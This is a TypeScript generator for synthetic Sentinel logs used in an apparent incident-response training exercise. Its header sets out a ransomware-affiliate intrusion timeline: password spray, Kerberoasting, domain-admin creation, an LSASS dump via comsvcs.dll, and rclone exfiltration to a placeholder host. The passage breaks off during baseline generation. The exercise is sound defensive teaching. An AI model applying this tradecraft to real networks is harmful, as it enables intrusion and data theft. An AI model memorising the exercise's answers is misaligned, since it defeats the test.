/**
 * Room "ir-capstone-case-file", "Operation Night Shift" (Kittering Components Ltd, a UK
 * manufacturer with two plants): the Microsoft Sentinel workspace the learner investigates.
 * Native table and column names (SecurityEvent, the Defender XDR Device* tables streamed into
 * Sentinel, CommonSecurityLog from a FortiGate over CEF, SigninLogs, AuditLogs); fictional values.
 *
 * Window: Sunday 8 November 2026 00:00 UTC to now, Wednesday 11 November 08:00 UTC. The UK is on
 * UTC in November, so every clock here is UTC.
 *
 * The intrusion (visible copy), behaviour consistent with published Akira affiliate tradecraft:
 *   Mon 9 Nov  01:12-01:57  password spray on the field-service VPN portal (LDAP, no MFA) from
 *                           198.51.100.149: 15 names, round robin, 44 failures (4625 on KC-DC01 for
 *                           each LDAP bind the FortiGate makes from 10.73.0.1)
 *              01:58:41     m.hesketh tunnel up from 198.51.100.149 (39424 + 39947), tunnel 10.73.250.37
 *              02:03:15     RDP to KC-P2-SUP01 (NLA type 3, then type 10)
 *              02:06-02:14  nltest, net group, setspn discovery
 *              02:31:40     Kerberoast: RC4 (0x17) ticket for svc_sqlbak, 4769 on KC-DC02 (Telford's DC)
 *              02:44:10     tunnel down. The ticket is cracked offline (nothing logs that)
 *   Tue 10 Nov 22:47:12     back from 198.51.100.163, tunnel 10.73.250.41 (up until 04:14 Wednesday); 22:49:30 RDP to SUP01
 *              22:51        two Entra sign-ins as m.hesketh stop at MFA (50074)
 *              22:53-22:55  SoftPerfect NetScan over the two server subnets (38 live hosts)
 *              22:56:10     runas svc_sqlbak (4648 localhost, 4624 type 2); 22:57:31 mstsc to KC-DC01
 *              22:58:02     svc_sqlbak RDP to KC-DC01 (type 10, 4672)
 *              23:02:44     kc.support created and added to Domain Admins (4720, 4722, 4724, 4738, 4728)
 *              23:09:18     ntdsutil IFM copy; 23:14:51 robocopy to \\KC-P2-SUP01\C$ (type 3 on SUP01)
 *              23:24:37     kc.support RDP to KC-BKP01, Veeam stored credentials read (vb.ps1)
 *              23:31:08     Entra Connect sync adds kc.support to Entra ID (AuditLogs)
 *              23:41:15     AnyDesk installed as a service on SUP01 from m.hesketh's session (4697)
 *              23:52:20     kc.support RDP to KC-FS02; 23:58:47 comsvcs.dll MiniDump of LSASS (PID 708)
 *   Wed 11 Nov 00:12-00:38  WinRAR staging: e.part1-8.rar (33.9 GB) and h.rar (0.71 GB)
 *              00:41-03:52  rclone to s3.drift-store.example (198.51.100.156), 16 sessions in two waves of 8, 35.1 GB;
 *                           the last close record is 03:52:16
 *              04:05:33     archives and the dump deleted (kc.support's RDP session on KC-FS02, still open from SUP01)
 *              06:41:09     AnyDesk session (outbound ConnectionSuccess to the vendor's relay)
 *              07:55:12     the real Mel Hesketh signs in from home with MFA (the look-alike)
 *
 * Look-alikes (each provably benign from the rows): KC-JMP01 admin RDP; the 14 other sprayed names;
 * the nightly Veeam offsite copy to 192.0.2.157 (5 sessions of about 8.2 GB, port 6180); the Tuesday
 * authenticated scan from KC-SCAN01 as svc_vulnscan; patch night; j.rourke's help-desk reset;
 * Mel's real 07:55 sign-in; svc_sqlbak's nightly batch (type 4) and service (type 5) logons.
 *
 * Two copies from one generator: VISIBLE (the evidence) and SHADOW (never leaves the server). Every
 * value a step's prompt names stays the same in both (KC-FS02, KC-P2-SUP01, 10.73.32.14, 10.73.250.41,
 * 198.51.100.149, m.hesketh); what each pivot RETURNS changes, so a query that types in values read
 * on the screen fails the shadow. Shadow differences: night-1 tunnel 10.73.250.53, night-2 public
 * address 198.51.100.158, Mel's Monday from a hotel (192.0.2.142, tunnel .19), adm.k.lisle on KC-FS02
 * at 22:05, 17 sprayed names, kc.support listing a share on KC-SQL01, exfiltration of 34.8 GB in 15
 * sessions to the same destination, the Veeam copy 20 minutes later, the scan an hour later.
 *
 * Address plan: 192.0.2.0/24 holds home connections and providers (Microsoft, Cobbold, AnyDesk's relay),
 * 198.51.100.0/24 only the actor's addresses, 203.0.113.234 is Kittering's own egress. VPN pools:
 * 10.73.250.0/24 (field service), 10.73.251.0/24 (staff portal).
 *
 * Collection framing (taught in reading 2): SecurityEvent from every DC and server; MDE devices on
 * the server and Plant 2 subnets only; MDE tables carry TimeGenerated and Timestamp; FortiGate long-lived
 * session statistics are off, so only the 00013 close record carries a session's bytes.
 */
import type { MissionDataset, MissionTable } from "../types";

const NOW = "2026-11-11T08:00:00Z";
const DOMAIN = "kittering.example";
const NB = "KITTERING";
const SID = "S-1-5-21-2286417730-1932577404-3317254185";

function rng(seed: number) {
  let a = seed >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const p2 = (n: number) => String(n).padStart(2, "0");
/** Deterministic hex of length n from a string: the same binary keeps the same hash on every row and copy. */
function hashOf(text: string, n: number): string {
  let out = "";
  let h = 2166136261 >>> 0;
  for (let round = 0; out.length < n; round++) {
    for (const ch of `${round}|${text}`) h = Math.imul(h ^ ch.charCodeAt(0), 16777619) >>> 0;
    h = Math.imul(h ^ (h >>> 13), 0x5bd1e995) >>> 0;
    out += h.toString(16).padStart(8, "0");
  }
  return out.slice(0, n);
}
/** A stable object id (GUID form) for a user, group, device or app name. */
function guidOf(text: string): string {
  const x = hashOf(`guid:${text}`, 32);
  return `${x.slice(0, 8)}-${x.slice(8, 12)}-4${x.slice(13, 16)}-${"89ab"[parseInt(x[16], 16) % 4]}${x.slice(17, 20)}-${x.slice(20, 32)}`;
}
/** ISO time on day `d` of November 2026 (UTC). Minutes and seconds may overflow; Date normalises them. */
function at(d: number, h: number, m: number, s = 0): string {
  return new Date(Date.UTC(2026, 10, d, h, m, s)).toISOString().replace(".000Z", "Z");
}
const addSec = (iso: string, s: number) => new Date(Date.parse(iso) + s * 1000).toISOString().replace(".000Z", "Z");
const fqdn = (host: string) => `${host}.${DOMAIN}`;
const mde = (host: string) => fqdn(host).toLowerCase();

// ─── The company ──────────────────────────────────────────────────────────────

const HOST_IP: Record<string, string> = {
  "KC-DC01": "10.73.1.10", "KC-DC02": "10.73.32.10", "KC-FS02": "10.73.1.22", "KC-P2-SUP01": "10.73.32.14",
  "KC-JMP01": "10.73.1.15", "KC-BKP01": "10.73.1.30", "KC-SCAN01": "10.73.1.25", "KC-SQL01": "10.73.1.40",
  "KC-SYNC01": "10.73.1.35", "KC-MES01": "10.73.32.20", "KC-PRN01": "10.73.1.45", "KC-APP01": "10.73.1.50",
  "KC-WSUS01": "10.73.1.55",
  "KC-P2-HMI01": "10.73.33.11", "KC-P2-HMI02": "10.73.33.12", "KC-P2-HMI03": "10.73.33.13", "KC-P2-HMI04": "10.73.33.14",
};
const SERVERS = ["KC-DC01", "KC-DC02", "KC-FS02", "KC-P2-SUP01", "KC-JMP01", "KC-BKP01", "KC-SCAN01", "KC-SQL01", "KC-SYNC01", "KC-MES01", "KC-PRN01", "KC-APP01", "KC-WSUS01"];
const HMIS = ["KC-P2-HMI01", "KC-P2-HMI02", "KC-P2-HMI03", "KC-P2-HMI04"];
const WORKSTATIONS = [
  ...Array.from({ length: 18 }, (_, i) => [`KC-ENG-WS${p2(i + 1)}`, `10.73.10.${21 + i}`]),
  ...Array.from({ length: 6 }, (_, i) => [`KC-FIN-WS${p2(i + 1)}`, `10.73.12.${21 + i}`]),
  ...Array.from({ length: 4 }, (_, i) => [`KC-HR-WS${p2(i + 1)}`, `10.73.14.${21 + i}`]),
] as [string, string][];

const FW_IN = "10.73.0.1";
const FW_OUT = "203.0.113.234";
const MEL_HOME = "192.0.2.89";
const SPRAY_IP = "198.51.100.149";
const EXFIL_IP = "198.51.100.156";
const EXFIL_HOST = "s3.drift-store.example";
const VEEAM_IP = "192.0.2.157";
const ANYDESK_RELAY = "192.0.2.66";

/** The field-service portal group, VPN-FieldService (23 members). */
const ENGINEERS = [
  "m.hesketh", "t.gwilliam", "r.fairclough", "j.brackenbury", "s.mabry", "d.dunstan", "a.dunstone", "b.eddy",
  "c.gilbart", "d.laity", "e.mildren", "f.prowse", "g.rodda", "h.sandercock", "i.teague", "j.vivian",
  "k.hichens", "l.bawden", "m.clemo", "n.friggens", "o.glasson", "p.hosken", "r.keast",
];
/** Office staff (Entra ID and the file server). */
const STAFF = [
  "s.lanyon", "t.nicholls", "u.oates", "v.pengelly", "w.roskilly", "a.stephens", "b.trounson", "c.varcoe",
  "d.wearne", "e.annear", "f.blamey", "g.couch", "h.endean", "i.furse", "j.grose", "k.ivey", "l.jago",
  "m.knuckey", "n.menear", "o.northey", "p.pollard", "r.reseigh", "s.skewes", "t.uglow", "u.venning",
  "v.wills", "w.davey", "x.escott", "j.rourke", "g.pryor",
];
const ADMINS = ["adm.r.okonedo", "adm.k.lisle"];

/** Fixed RIDs so a SID is stable across copies. */
const RID: Record<string, number> = { "kc.support": 2311, "svc_sqlbak": 1187, "m.hesketh": 1342, "adm.r.okonedo": 1106, "adm.k.lisle": 1131, "svc_vulnscan": 1209, "j.rourke": 1488, "y.treharne": 2310, "svc_plotter": 1162 };
function sidOf(user: string): string {
  if (RID[user]) return `${SID}-${RID[user]}`;
  let h = 0;
  for (const ch of user) h = (h * 31 + ch.charCodeAt(0)) >>> 0;
  return `${SID}-${1200 + (h % 1000)}`;
}

// ─── The cast (what changes in the shadow copy) ───────────────────────────────

interface Cast {
  seed: number;
  tunnel1: string;
  night2Ip: string;
  /** Mel's real daytime VPN sessions: day, public address, tunnel address. */
  melDays: [number, string, string][];
  /** Real portal members tried in the spray (m.hesketh is always last), and names that do not exist in AD. */
  sprayReal: string[];
  sprayFake: string[];
  /** Shadow: adm.k.lisle on KC-FS02 at 22:05 Tuesday. */
  lisleOnFs02: boolean;
  /** Shadow: kc.support lists a share on KC-SQL01 at 00:02 Wednesday. */
  sqlShare: boolean;
  /** rclone sessions: destination and bytes. */
  exfil: [string, number][];
  veeamShift: number;
  scanShift: number;
}

const GB = 1_000_000_000;

/** 16 sessions to 198.51.100.156: 35,103,417,856 bytes in all (the archives, protocol overhead, two retried parts). */
const VISIBLE_EXFIL: [string, number][] = [
  2_201_337_812, 2_188_904_551, 2_196_455_903, 2_179_820_117, 2_204_116_389, 2_190_377_042, 2_185_663_918, 2_199_012_734,
  2_193_548_201, 2_187_299_465, 2_202_871_356, 2_189_944_078, 2_194_706_623, 2_183_515_290, 2_197_628_377, 2_208_235_800,
].map(b => [EXFIL_IP, b]);
export const EXFIL_TOTAL_BYTES = VISIBLE_EXFIL.reduce((s, [, b]) => s + b, 0);

/** Shadow: the same destination, other sessions and another total (34.8 GB in 15 sessions). */
const SHADOW_EXFIL: [string, number][] = [
  2_331_004_118, 2_326_315_440, 2_319_118_902, 2_322_847_371, 2_310_563_014, 2_318_904_355, 2_324_119_886, 2_315_438_207,
  2_317_802_563, 2_313_271_930, 2_322_640_118, 2_309_355_741, 2_325_917_026, 2_317_201_328, 2_329_602_655,
].map(b => [EXFIL_IP, b]);

const VISIBLE: Cast = {
  seed: 3501,
  tunnel1: "10.73.250.37",
  night2Ip: "198.51.100.163",
  melDays: [[9, MEL_HOME, "10.73.250.12"], [10, MEL_HOME, "10.73.250.12"]],
  sprayReal: ["t.gwilliam", "r.fairclough", "j.brackenbury", "s.mabry", "d.dunstan", "m.hesketh"],
  sprayFake: ["a.kilbride", "p.oakhurst", "n.yelland", "c.tregear", "h.bolitho", "e.trewin", "l.carlyon", "g.angove", "w.sobey"],
  lisleOnFs02: false,
  sqlShare: false,
  exfil: VISIBLE_EXFIL,
  veeamShift: 0,
  scanShift: 0,
};

const SHADOW: Cast = {
  seed: 9077,
  tunnel1: "10.73.250.53",
  night2Ip: "198.51.100.158",
  melDays: [[9, "192.0.2.142", "10.73.250.19"], [10, MEL_HOME, "10.73.250.12"]],
  sprayReal: ["t.gwilliam", "c.gilbart", "e.mildren", "g.rodda", "i.teague", "k.hichens", "o.glasson", "m.hesketh"],
  sprayFake: ["k.penberthy", "b.hambly", "f.retallick", "o.spargo", "v.tonkin", "i.vosper", "y.woolcock", "u.chegwidden", "q.coad"],
  lisleOnFs02: true,
  sqlShare: true,
  exfil: SHADOW_EXFIL,
  veeamShift: 20,
  scanShift: 60,
};

// ─── Row builders ─────────────────────────────────────────────────────────────

type Row = Record<string, unknown>;

const ACTIVITY: Record<number, string> = {
  4608: "4608 - Windows is starting up.",
  4624: "4624 - An account was successfully logged on.",
  4625: "4625 - An account failed to log on.",
  4648: "4648 - A logon was attempted using explicit credentials.",
  4672: "4672 - Special privileges assigned to new logon.",
  4688: "4688 - A new process has been created.",
  4697: "4697 - A service was installed in the system.",
  4720: "4720 - A user account was created.",
  4722: "4722 - A user account was enabled.",
  4724: "4724 - An attempt was made to reset an account's password.",
  4728: "4728 - A member was added to a security-enabled global group.",
  4738: "4738 - A user account was changed.",
  4740: "4740 - A user account was locked out.",
  4768: "4768 - A Kerberos authentication ticket (TGT) was requested.",
  4769: "4769 - A Kerberos service ticket was requested.",
  4771: "4771 - Kerberos pre-authentication failed.",
};

const PRIVS = "SeSecurityPrivilege\r\n\t\t\tSeBackupPrivilege\r\n\t\t\tSeRestorePrivilege\r\n\t\t\tSeTakeOwnershipPrivilege\r\n\t\t\tSeDebugPrivilege\r\n\t\t\tSeSystemEnvironmentPrivilege\r\n\t\t\tSeLoadDriverPrivilege\r\n\t\t\tSeImpersonatePrivilege\r\n\t\t\tSeDelegateSessionUserImpersonatePrivilege\r\n\t\t\tSeEnableDelegationPrivilege";

class Builder {
  r: () => number;
  se: Row[] = [];
  dpe: Row[] = [];
  dle: Row[] = [];
  dne: Row[] = [];
  dfe: Row[] = [];
  csl: Row[] = [];
  sign: Row[] = [];
  audit: Row[] = [];
  private tun = 0;
  /** The newest logon id per host and account: the SubjectLogonId of what that session runs. */
  sessions = new Map<string, string>();
  constructor(public c: Cast) { this.r = rng(c.seed); }
  sessionOf(host: string, user: string) { return this.sessions.get(`${host}|${user}`.toLowerCase()) ?? (user === "system" ? "0x3e7" : ""); }

  int(n: number) { return Math.floor(this.r() * n); }
  pick<T>(a: T[]): T { return a[this.int(a.length)]; }
  hex(n: number) { return Array.from({ length: n }, () => "0123456789abcdef"[this.int(16)]).join(""); }
  guid() { return `${this.hex(8)}-${this.hex(4)}-4${this.hex(3)}-${"89ab"[this.int(4)]}${this.hex(3)}-${this.hex(12)}`; }
  logonId() { return `0x${(0x100000 + this.int(0xeffffff)).toString(16)}`; }
  pid() { return 4 * (120 + this.int(3900)); }
  port() { return 49152 + this.int(16000); }

  // SecurityEvent
  ev(time: string, host: string, id: number, o: Row): Row {
    const row: Row = { TimeGenerated: time, Computer: fqdn(host), EventID: id, Activity: ACTIVITY[id], ...o };
    this.se.push(row);
    return row;
  }

  /** 4624 (plus 4672 for admins) and, on an MDE device, the matching DeviceLogonEvents row. */
  logon(time: string, host: string, user: string, type: number, ip: string, o: { ws?: string; admin?: boolean; machine?: boolean; mdeOnly?: boolean; seOnly?: boolean; domain?: string; id?: string } = {}): string {
    const id = o.id ?? this.logonId();
    if (type === 2 || type === 10 || type === 4 || type === 5) this.sessions.set(`${host}|${user}`.toLowerCase(), id);
    const domain = o.domain ?? NB;
    const proc = type === 10 ? "User32 " : type === 2 ? "seclogo" : type === 3 ? (this.r() < 0.7 ? "Kerberos" : "NtLmSsp ") : "Advapi  ";
    const pkg = type === 3 ? (proc === "Kerberos" ? "Kerberos" : "NTLM") : type === 8 ? "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0" : "Negotiate";
    if (!o.mdeOnly) {
      this.ev(time, host, 4624, {
        Account: `${domain}\\${user}`, AccountType: o.machine ? "Machine" : "User", SubjectUserName: type === 3 || type === 8 ? "-" : `${host}$`,
        TargetUserName: user, TargetDomainName: domain, TargetLogonId: id, TargetSid: o.machine ? "" : sidOf(user), LogonType: type,
        LogonProcessName: proc, AuthenticationPackageName: pkg, IpAddress: ip || "-", IpPort: ip && ip !== "-" ? String(this.port()) : "-",
        WorkstationName: o.ws ?? "-",
      });
      if (o.admin) this.ev(addSec(time, 0), host, 4672, { Account: `${domain}\\${user}`, AccountType: "User", SubjectUserName: user, SubjectLogonId: id, PrivilegeList: PRIVS });
    }
    if (!o.seOnly && HOST_IP[host]) {
      const words: Record<number, string> = { 2: "Interactive", 3: "Network", 4: "Batch", 5: "Service", 8: "NetworkCleartext", 10: "RemoteInteractive" };
      this.dle.push({
        TimeGenerated: time, Timestamp: time, DeviceName: mde(host), ActionType: "LogonSuccess", LogonType: words[type], AccountDomain: domain.toLowerCase(),
        AccountName: user, RemoteIP: ip && ip !== "-" && ip !== "127.0.0.1" ? ip : "", RemoteDeviceName: o.ws && o.ws !== "-" ? o.ws : "",
        IsLocalAdmin: !!o.admin, LogonId: parseInt(id, 16), Protocol: type === 3 ? (proc === "Kerberos" ? "Kerberos" : "NTLM") : type === 10 ? "Negotiate" : "",
      });
    }
    return id;
  }

  /** An RDP logon with Network Level Authentication: type 3 just before type 10. */
  rdp(time: string, host: string, user: string, ip: string, ws: string, admin = false, id?: string): string {
    // A domain-joined client asks its site DC for a TERMSRV ticket first (Kerberos); a client from the VPN pool uses NTLM.
    if (/^10\.73\.(1|32|10|12|14|33)\./.test(ip)) {
      const dc = ip.startsWith("10.73.32.") || ip.startsWith("10.73.33.") ? "KC-DC02" : "KC-DC01";
      this.ev(addSec(time, -2), dc, 4769, {
        Account: `${user}@${DOMAIN.toUpperCase()}`, AccountType: "User", TargetUserName: `${user}@${DOMAIN.toUpperCase()}`, TargetDomainName: DOMAIN.toUpperCase(),
        ServiceName: `${host}$`, TicketEncryptionType: "0x12", TicketOptions: "0x40810010", Status: "0x0", IpAddress: `::ffff:${ip}`, IpPort: String(this.port()),
      });
    }
    this.logon(addSec(time, -1), host, user, 3, ip, { ws, seOnly: true });
    return this.logon(time, host, user, 10, ip, { ws, admin, id });
  }

  /** A TGT request on the site DC (4768). */
  tgt(time: string, dc: string, user: string, ip: string) {
    this.ev(time, dc, 4768, {
      Account: `${NB}\\${user}`, AccountType: "User", TargetUserName: user, TargetDomainName: NB, TargetSid: sidOf(user), ServiceName: "krbtgt",
      TicketEncryptionType: "0x12", TicketOptions: "0x40810010", Status: "0x0", IpAddress: `::ffff:${ip}`, IpPort: String(this.port()),
    });
  }

  proc(time: string, host: string, user: string, file: string, folder: string, cmd: string, parent: string, parentCmd: string, o: { pid?: number; ppid?: number; grand?: string; integrity?: string; sha?: string; domain?: string; se4688?: boolean } = {}) {
    const pid = o.pid ?? this.pid();
    const grand = o.grand ?? (parent === "explorer.exe" ? "userinit.exe" : parent === "svchost.exe" || parent === "services.exe" ? "wininit.exe" : parent === "cmd.exe" ? "explorer.exe" : "");
    const row: Row = {
      TimeGenerated: time, Timestamp: time, DeviceName: mde(host), ActionType: "ProcessCreated", AccountDomain: (o.domain ?? NB).toLowerCase(), AccountName: user,
      FileName: file, FolderPath: `${folder}\\${file}`, ProcessCommandLine: cmd, ProcessId: pid, SHA256: o.sha ?? hashOf(`${folder}\\${file}`.toLowerCase(), 64),
      ProcessIntegrityLevel: o.integrity ?? "High", InitiatingProcessFileName: parent, InitiatingProcessCommandLine: parentCmd,
      InitiatingProcessId: o.ppid ?? this.pid(), InitiatingProcessAccountName: user, InitiatingProcessParentFileName: grand,
    };
    this.dpe.push(row);
    // Windows Security 4688 is collected from every DC and server (not the HMIs).
    if (o.se4688 ?? SERVERS.includes(host)) {
      this.ev(time, host, 4688, {
        Account: `${o.domain ?? NB}\\${user}`, AccountType: "User", SubjectUserName: user === "system" ? `${host}$` : user, SubjectLogonId: this.sessionOf(host, user),
        NewProcessName: `${folder}\\${file}`, CommandLine: cmd, ParentProcessName: parent.includes("\\") ? parent : `C:\\Windows\\System32\\${parent}`,
      });
    }
    return pid;
  }

  file(time: string, host: string, action: string, name: string, folder: string, size: number | null, proc: string, cmd: string, user: string, o: { smb?: { ip: string; account: string; share: string } } = {}) {
    this.dfe.push({
      TimeGenerated: time, Timestamp: time, DeviceName: mde(host), ActionType: action, FileName: name, FolderPath: `${folder}\\${name}`,
      FileSize: size, SHA1: action === "FileDeleted" ? "" : hashOf(`${name}|${size}`.toLowerCase(), 40), InitiatingProcessFileName: o.smb ? "System" : proc,
      InitiatingProcessCommandLine: o.smb ? "" : cmd, InitiatingProcessAccountName: o.smb ? "system" : user,
      RequestProtocol: o.smb ? "SMB" : "Local", RequestSourceIP: o.smb?.ip ?? "", RequestAccountName: o.smb?.account ?? "", ShareName: o.smb?.share ?? "",
    });
  }

  net(time: string, host: string, rip: string, rport: number, proc: string, cmd: string, user: string, o: { url?: string; action?: string; proto?: string; lport?: number } = {}): number {
    const lport = o.lport ?? this.port();
    this.dne.push({
      TimeGenerated: time, Timestamp: time, DeviceName: mde(host), ActionType: o.action ?? "ConnectionSuccess", RemoteIP: rip, RemotePort: rport,
      RemoteUrl: o.url ?? "", LocalIP: HOST_IP[host], LocalPort: lport, Protocol: o.proto ?? "Tcp",
      InitiatingProcessFileName: proc, InitiatingProcessCommandLine: cmd, InitiatingProcessAccountName: user,
    });
    return lport;
  }

  // CommonSecurityLog (FortiGate over CEF)
  fgt(time: string, cls: string, o: Row) {
    const names: Record<string, [string, string, string]> = {
      "39426": ["event:vpn ssl-login-fail", "ssl-login-fail", "8"],
      "39424": ["event:vpn tunnel-up", "tunnel-up", "3"],
      "39947": ["event:vpn tunnel-up", "tunnel-up", "3"],
      "39425": ["event:vpn tunnel-down", "tunnel-down", "3"],
      "00013": ["traffic:forward close", "close", "3"],
    };
    const [activity, action, sev] = names[cls];
    this.csl.push({
      TimeGenerated: time, DeviceVendor: "Fortinet", DeviceProduct: "Fortigate", DeviceEventClassID: cls, Activity: activity, LogSeverity: sev,
      DeviceAction: action, DeviceEventCategory: cls === "00013" ? "traffic:forward" : "event:vpn", ...o,
    });
  }

  /** One SSL VPN session: two tunnel-up rows (web login, then the tunnel), later a tunnel-down with bytes. Returns the session id. */
  vpn(user: string, rem: string, tunnel: string, start: string, durSec: number, realm = "field-service", bytes?: [number, number]) {
    // Tunnel ids grow with time, as a FortiGate's do.
    const sid = 1_284_000 + Math.floor((Date.parse(start) - Date.parse("2026-11-08T00:00:00Z")) / 60000) * 3 + (++this.tun % 3);
    const ext = (logid: string, extra = "") => `FTNTFGTlogid=${logid};FTNTFGTremip=${rem};${extra}FTNTFGTrealm=${realm};FTNTFGTtunnelid=${sid}`;
    this.fgt(start, "39424", { DestinationUserName: user, SourceIP: "", Reason: "login successfully", Message: "SSL tunnel established", AdditionalExtensions: ext("0101039424", "FTNTFGTtunneltype=ssl-web;") });
    this.fgt(addSec(start, 2), "39947", { DestinationUserName: user, SourceIP: "", Reason: "tunnel established", Message: "SSL tunnel established", AdditionalExtensions: ext("0101039947", `FTNTFGTtunnelip=${tunnel};FTNTFGTtunneltype=ssl-tunnel;`) });
    const [sent, rcvd] = bytes ?? [2_000_000 + this.int(60_000_000), 10_000_000 + this.int(300_000_000)];
    this.fgt(addSec(start, durSec), "39425", { DestinationUserName: user, SourceIP: "", Reason: "tunnel closed", Message: "SSL tunnel shutdown", SentBytes: sent, ReceivedBytes: rcvd, AdditionalExtensions: ext("0101039425", `FTNTFGTtunnelip=${tunnel};FTNTFGTtunneltype=ssl-tunnel;FTNTFGTduration=${durSec};`) });
    return sid;
  }

  /** A forward-traffic close record (00013). */
  fwd(time: string, src: string, dst: string, dport: number, sent: number, rcvd: number, dur: number, o: { host?: string; app?: string; policy?: string; sport?: number } = {}) {
    const sid = 90_000_000 + this.int(9_000_000);
    this.fgt(time, "00013", {
      SourceIP: src, SourcePort: o.sport ?? this.port(), DestinationIP: dst, DestinationPort: dport, SentBytes: sent, ReceivedBytes: rcvd, DestinationUserName: "",
      Message: "", Reason: "", ExternalID: String(sid),
      AdditionalExtensions: `FTNTFGTlogid=0000000013;FTNTFGTduration=${dur};FTNTFGTpolicyname=${o.policy ?? "srv-egress"};${o.host ? `FTNTFGThostname=${o.host};` : ""}FTNTFGTapp=${o.app ?? "HTTPS.BROWSER"}`,
    });
  }

  signin(time: string, user: string, ip: string, o: Row = {}) {
    this.sign.push({
      TimeGenerated: time, UserPrincipalName: `${user}@${DOMAIN}`, UserDisplayName: displayName(user), AppDisplayName: "Microsoft Teams", ClientAppUsed: "Browser",
      IPAddress: ip, Location: "GB", ResultType: "0", ResultDescription: "", ConditionalAccessStatus: "success", AuthenticationRequirement: "singleFactorAuthentication",
      UserAgent: UA_EDGE, IsInteractive: true, CorrelationId: this.guid(),
      DeviceDetail: { deviceId: deviceId(user), operatingSystem: "Windows 11", browser: "Edge 130.0.0", isCompliant: true, isManaged: true },
      ...o,
    });
  }
}

const UA_EDGE = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0";
const UA_IOS = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1";
const UA_ACTOR = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36";

function displayName(user: string): string {
  const special: Record<string, string> = { "m.hesketh": "Mel Hesketh", "g.pryor": "Gethin Pryor", "j.rourke": "Jo Rourke", "adm.r.okonedo": "Ruth Okonedo (admin)", "adm.k.lisle": "Kerensa Lisle (admin)" };
  if (special[user]) return special[user];
  const [i, s] = user.split(".");
  return `${i.toUpperCase()}. ${s.charAt(0).toUpperCase()}${s.slice(1)}`;
}
function deviceId(user: string): string {
  return guidOf(`device:${user}`);
}

// ─── Baseline: a normal working week ──────────────────────────────────────────

const WORKDAYS = [9, 10]; // Monday, Tuesday (Wednesday ends at 08:00)

function baseline(b: Builder) {
  const { c } = b;
  const officeMinute = () => 7 * 60 + 30 + b.int(9 * 60);

  // File server share access in office hours (type 3), seen by SecurityEvent and MDE.
  for (const d of WORKDAYS) {
    for (let i = 0; i < 60; i++) {
      const m = officeMinute();
      const [ws, ip] = b.pick(WORKSTATIONS);
      const who = b.pick(STAFF);
      b.logon(at(d, 0, m, b.int(60)), "KC-FS02", who, 3, ip, { ws });
      if (i % 3 === 0) {
        const share = b.pick(["Engineering", "Quality", "HR", "Finance"]);
        const name = `${b.pick(["Q", "PO", "WI", "NCR", "DRG"])}-${2600 + b.int(400)}.${b.pick(["xlsx", "docx", "pdf"])}`;
        b.file(at(d, 0, m + 2, b.int(60)), "KC-FS02", "FileCreated", name, `D:\\Shares\\${share}\\${b.pick(["2026", "Current", "Working"])}`, 40_000 + b.int(900_000), "", "", "", { smb: { ip, account: `${NB}\\${who}`, share } });
      }
    }
  }
  for (let i = 0; i < 4; i++) { const [ws, ip] = b.pick(WORKSTATIONS); b.logon(at(11, 7, 2 + i * 11, b.int(60)), "KC-FS02", b.pick(STAFF), 3, ip, { ws }); }

  // Domain controllers: machine and user network logons (a sample), normal AES service tickets, typos (4771).
  for (const d of [8, 9, 10, 11]) {
    const n = d === 8 ? 14 : d === 11 ? 16 : 64;
    for (let i = 0; i < n; i++) {
      const dc = b.r() < 0.7 ? "KC-DC01" : "KC-DC02";
      const hour = d === 11 ? 6 + b.int(2) : d === 8 ? b.int(24) : 7 + b.int(10);
      const [ws, ip] = dc === "KC-DC02" ? b.pick(HMIS.map(h => [h, HOST_IP[h]] as [string, string])) : b.pick(WORKSTATIONS);
      if (b.r() < 0.5) b.logon(at(d, hour, b.int(60), b.int(60)), dc, `${ws}$`, 3, ip, { machine: true, seOnly: true });
      else b.logon(at(d, hour, b.int(60), b.int(60)), dc, b.pick(STAFF), 3, ip, { seOnly: true });
      const svc = b.pick([["KC-FS02$", "cifs/KC-FS02.kittering.example"], ["KC-SQL01$", "MSSQLSvc/KC-SQL01.kittering.example:1433"], ["KC-APP01$", "HTTP/KC-APP01.kittering.example"], ["KC-MES01$", "HTTP/KC-MES01.kittering.example"], ["KC-PRN01$", "cifs/KC-PRN01.kittering.example"]]);
      const who = b.pick(STAFF);
      b.ev(at(d, hour, b.int(60), b.int(60)), dc, 4769, {
        Account: `${who}@${DOMAIN.toUpperCase()}`, AccountType: "User", TargetUserName: `${who}@${DOMAIN.toUpperCase()}`, TargetDomainName: DOMAIN.toUpperCase(),
        ServiceName: svc[0], TicketEncryptionType: "0x12", TicketOptions: "0x40810000", Status: "0x0", IpAddress: `::ffff:${ip}`, IpPort: String(b.port()),
      });
    }
  }
  // svc_plotter: an old plotter's service account, explicitly RC4 (a benign look-alike for the RC4 hunt).
  for (const d of [9, 10]) {
    b.ev(at(d, 8, 12 + d, 31), "KC-DC01", 4769, {
      Account: `c.varcoe@${DOMAIN.toUpperCase()}`, AccountType: "User", TargetUserName: `c.varcoe@${DOMAIN.toUpperCase()}`, TargetDomainName: DOMAIN.toUpperCase(),
      ServiceName: "svc_plotter", TicketEncryptionType: "0x17", TicketOptions: "0x40810000", Status: "0x0", IpAddress: "::ffff:10.73.10.27", IpPort: String(b.port()),
    });
  }
  // Typos: Kerberos pre-authentication failures on the DCs.
  for (let i = 0; i < 12; i++) {
    const d = b.pick(WORKDAYS);
    const [, ip] = b.pick(WORKSTATIONS);
    const who = b.pick(STAFF);
    b.ev(at(d, 7 + b.int(10), b.int(60), b.int(60)), b.r() < 0.8 ? "KC-DC01" : "KC-DC02", 4771, {
      Account: `${NB}\\${who}`, AccountType: "User", TargetUserName: who, TargetSid: sidOf(who), ServiceName: `krbtgt/${NB}`, Status: "0x18", IpAddress: `::ffff:${ip}`, IpPort: String(b.port()),
    });
  }
  // Two lockouts on Monday morning, and j.rourke's on Tuesday (then her help-desk reset, INC0093847).
